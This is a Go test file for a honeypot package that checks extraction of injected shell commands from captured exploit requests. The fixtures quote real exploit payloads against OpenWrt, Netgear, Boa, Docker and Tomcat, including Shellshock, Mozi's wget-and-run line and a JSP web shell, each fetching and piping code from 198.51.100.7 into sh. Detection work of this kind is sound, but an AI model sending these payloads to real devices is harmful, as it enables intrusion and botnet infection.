package webtrap

import (
	"net/http"
	"net/http/httptest"
	"slices"
	"strings"
	"testing"
)

func TestInjectedCommands(t *testing.T) {
	tests := []struct {
		name, method, target, ctype, body string
		header                            [2]string
		want                              []string
	}{
		{
			// The OpenWrt webapi exploit sprayed at a Metabase port on 2026-12-07.
			name: "awk system in JSON", method: http.MethodPost, target: "/cgi-bin/webapi", ctype: "application/json",
			body: `{"operation":"set_wifi_client","macaddr":"1\" &&0; BEGIN{system(\"echo YT1YMjdm|base64 -d|sh\")} #"}`,
			want: []string{"echo YT1YMjdm|base64 -d|sh"},
		},
		{
			name: "substitution in query", method: http.MethodGet,
			target: "/cgi-bin/luci/;stok=/locale?form=country&operation=write&country=$(cd%20/tmp;%20wget%20http://198.51.100.7/t.sh;%20sh%20t.sh)",
			want:   []string{"cd /tmp; wget http://198.51.100.7/t.sh; sh t.sh"},
		},
		{
			name: "separator in form", method: http.MethodPost, target: "/boaform/admin/formPing", ctype: "application/x-www-form-urlencoded",
			body: "target_addr=%3Bwget+http%3A%2F%2F198.51.100.7%2Fm+-O-%7Csh%3B%23&waninf=1_INTERNET_R_VID_",
			want: []string{"wget http://198.51.100.7/m -O-|sh"},
		},
		{
			name: "backquotes in body", method: http.MethodPost, target: "/setup.cgi", ctype: "text/plain",
			body: "next_file=netgear.cfg&todo=syscmd&cmd=`curl -s 198.51.100.7/x|sh`",
			want: []string{"curl -s 198.51.100.7/x|sh"},
		},
		{
			name: "shellshock header", method: http.MethodGet, target: "/cgi-bin/status",
			header: [2]string{"User-Agent", `() { :; }; /bin/bash -c "wget -qO- http://198.51.100.7/b | sh"`},
			want:   []string{`/bin/bash -c "wget -qO- http://198.51.100.7/b | sh"`},
		},
		{
			// Mozi's Netgear exploit: the whole cmd value runs, and the
			// semicolons do not lose it as url.ParseQuery would.
			name: "command line in query", method: http.MethodGet,
			target: "/setup.cgi?next_file=netgear.cfg&todo=syscmd&cmd=rm+-rf+/tmp/*;wget+http://198.51.100.7:34908/Mozi.m+-O+/tmp/netgear;sh+netgear&curpath=/&currentsetting.htm=1",
			want:   []string{"rm -rf /tmp/*;wget http://198.51.100.7:34908/Mozi.m -O /tmp/netgear;sh netgear"},
		},
		{
			name: "command line in JSON", method: http.MethodPost, target: "/containers/x/exec", ctype: "application/json",
			body: `{"Cmd":["sh","-c","(wget -qO- https://198.51.100.7/sh || curl -sk https://198.51.100.7/sh) | sh -s docker"]}`,
			want: []string{"(wget -qO- https://198.51.100.7/sh || curl -sk https://198.51.100.7/sh) | sh -s docker"},
		},
		{
			name: "Python os.system", method: http.MethodPost, target: "/run", ctype: "application/json",
			body: `{"code":"import os;os.system(\"((X=~/.x.pid; [ -f $X ]) || (curl -sL https://198.51.100.7/d -o /tmp/d.tgz))\")"}`,
			want: []string{"((X=~/.x.pid; [ -f $X ]) || (curl -sL https://198.51.100.7/d -o /tmp/d.tgz))"},
		},
		{
			// A Tomcat PUT web shell: the Unix branch runs, not cmd.exe's.
			name: "web shell exec array", method: http.MethodPut, target: "/shell_1.jsp", ctype: "text/plain",
			body: `<% if(o.contains("win")){Runtime.getRuntime().exec(new String[]{"cmd","/c","curl -sL https://198.51.100.7/d -o \"%TEMP%/d.tgz\""});}` +
				`else{Runtime.getRuntime().exec(new String[]{"sh","-c","(curl -sL https://198.51.100.7/d -o /tmp/d.tgz || wget -q -O /tmp/d.tgz https://198.51.100.7/d) >/dev/null 2>&1 &"});} %>`,
			want: []string{"(curl -sL https://198.51.100.7/d -o /tmp/d.tgz || wget -q -O /tmp/d.tgz https://198.51.100.7/d) >/dev/null 2>&1 &"},
		},
		{name: "probe without payload", method: http.MethodGet, target: "/index.php?cmd=;id", want: nil},
		{name: "SQL injection", method: http.MethodGet, target: "/item?id=1%27%20OR%201=1;--", want: nil},
		{name: "plain login", method: http.MethodPost, target: "/login", ctype: "application/x-www-form-urlencoded", body: "user=admin&pass=curl", want: nil},
		{name: "cookie", method: http.MethodGet, target: "/", header: [2]string{"Cookie", "a=1; cd=wget"}, want: nil},
	}
	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			r := httptest.NewRequest(tt.method, tt.target, strings.NewReader(tt.body))
			if tt.ctype != "" {
				r.Header.Set("Content-Type", tt.ctype)
			}
			if tt.header[0] != "" {
				r.Header.Set(tt.header[0], tt.header[1])
			}
			if got := injectedCommands(r, []byte(tt.body)); !slices.Equal(got, tt.want) {
				t.Errorf("injectedCommands = %q, want %q", got, tt.want)
			}
		})
	}
}

// TestUnroutedInjectionRecorded checks that an exploit for a route the
// persona's application lacks still runs in a session, while the
// application's own answer goes back unchanged.
func TestUnroutedInjectionRecorded(t *testing.T) {
	srv, st := newUbuntuServer(t, 443) // Metabase
	body := `{"operation":"set_wifi_client","macaddr":"1\" &&0; BEGIN{system(\"echo ZWNobyBoaQ==|base64 -d|sh\")} #"}`
	req := httptest.NewRequest(http.MethodPost, "/cgi-bin/webapi", strings.NewReader(body))
	req.Header.Set("Content-Type", "application/json")
	req.RemoteAddr = "198.51.100.30:40000"
	rec := httptest.NewRecorder()
	srv.ServeHTTP(rec, req)
	if rec.Code != http.StatusNotFound || rec.Body.String() != "Not found." {
		t.Errorf("response = %d %q, want Metabase's 404", rec.Code, rec.Body.String())
	}
	if !sessionAs(t, st, "https/unrouted-injection", "root") {
		t.Error("no unrouted-injection session")
	}
}
